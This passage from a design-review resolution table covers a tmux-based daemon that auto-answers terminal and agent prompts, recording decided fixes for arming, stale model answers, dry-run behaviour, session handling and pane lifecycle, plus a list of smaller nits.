| R5-3 | IR3, CD2, DC4 | Arming evaluates a prompt already on screen at daemon start, which contradicts the brief's line 264 ("Prompts already on screen when the engine starts trigger nothing"). A daemon restart also forgets `uncertain` sends. | **Decided from the record (brief line 264):** the first arm after daemon start, a reseed or a resize suppresses the whole screen, including the live region. The live region is evaluated only on the arm after a program change this daemon saw, so a freshly started `apt [Y/n]` still works. |
| R5-4 | IR4, CD5 | `go:embed` cannot reach `internal/install/litty.tmux` from `cmd/litty`. | Add `internal/install/install.go` (`//go:embed litty.tmux`) to file 20. |
| R5-5 | DC1 | A model answer about prompt A can approve prompt B when B has the same anchor row. | `LLMAnswers` stores the SHA-256 of the rows the question was asked about. `Check` refuses with `llm_stale` when the fresh block differs. |
| R5-6 | DC2 | `dry_run` changes live behaviour: it stops lower rules and consumes or locks prompts. | `would_*` results do not stop lower rules, consume anchors or lock blocks. |
| R5-7 | DC3 | `type` reports `sent` when only the pasted text changed and the Enter may not have submitted. | With `enter`, `sent` needs a post-send capture whose cursor row matches `cursor_line` again; otherwise `uncertain`. New spike question: does each agent accept paste followed by Enter? |
| R5-8 | DC5 | `menu_open` uses only the rule's own `option_line`, so the rule can switch it off. Empty `type` text equals a bare Enter. | `menu_open` uses every loaded rule's `option_line` and the largest `prompt_rows` and `footer_rows`. Empty or whitespace-only `type` text is refused (`empty_text`). |
| R5-9 | DC6 | When the last `_litty` window closes, the session is destroyed and the person is detached (`detach-on-destroy on`). | Set `detach-on-destroy previous` on `_litty` when it is created. New integration test. |
| R5-10 | CD1, DC7 | "A plain `tmux attach` never picks `_litty`" is false: with every session attached, tmux picks the most recently used one. | Correct the claim. Risks: while `_litty` exists, use `tmux attach -t <name>`. |
| R5-11 | CD3 | Pane lifecycle is unspecified: first sight, freeing state, layout parsing, zoomed panes. | First sight is the initial `list-panes`, or a pane ID in a `%layout-change` window layout (not the visible layout) that the daemon has not seen. A pane is freed when a `%layout-change` or `%window-close` no longer contains it. The layout parser follows tmux's `csum,WxH,X,Y{…}/[…],id` grammar. Size comes from the visible layout, and panes hidden by zoom are not freed. |
| R5-12 | ZO2 | Drop file 28 (the plugin patch). | **CONTEST:** the plugin waits so that a restored agent's start-up queries (such as Codex's palette query) get answered. A resize reseed does not replace that. File 28 stays. |

## Nits (PROPOSE FIX)

- **ZO3.** Keep `@litty_cc` (it stops the pairing mark from always showing).
- **ZO4.** Keep the BEL (the brief asks for "flag and bell").
- **ZO5, CD7.** The node and python name heuristic is built after the spike measures the names, and lists value-taking options per interpreter.
- **ZO6.** Add an `llm_choice` example in a condition.
- **ZO7.** Goals and CUJs point to files 12 and 19 instead of restating mechanics.
- **ZO8.** `reload.result` moves to `SRUNDIR`, and `SSTATEDIR` is dropped.
- **IR5.** `LLM` gains `threshold`, `margin` and the hit row texts.
- **IR6, DC13.** The daemon uses `os.Executable()` with the same character check, and refuses to start otherwise.
- **IR7.** A disarmed pane's worker runs a 5 s arming timer after each settle.
- **DC8.** The CUJ 1 example tolerates borders, and its fixtures use the pack rule.
- **DC9.** Record the Go and control-mode decisions in the brief and cite them.
- **DC10.** Rows below the footer are suppressed too.
- **DC11.**
  - Expired or dropped `run` requests delete their run file.
  - The Overview wording is corrected.
- **DC12.** Goal 3 says "at most one send" per prompt occurrence.
- **DC14.**
  - The lock file is opened with `O_RDWR|O_CREATE` and no truncation.
  - The PID is written only after `flock` succeeds.
- **CD6.** Every tmux child runs with `-u`.
- **CD8.** State why the brief's "pause during a restore" is covered by arming.
- **CD9.**
  - Restored `_litty` shell windows are killed at daemon start when they have no run file.
  - Continuum's `list-clients` comparison is added to Risks.
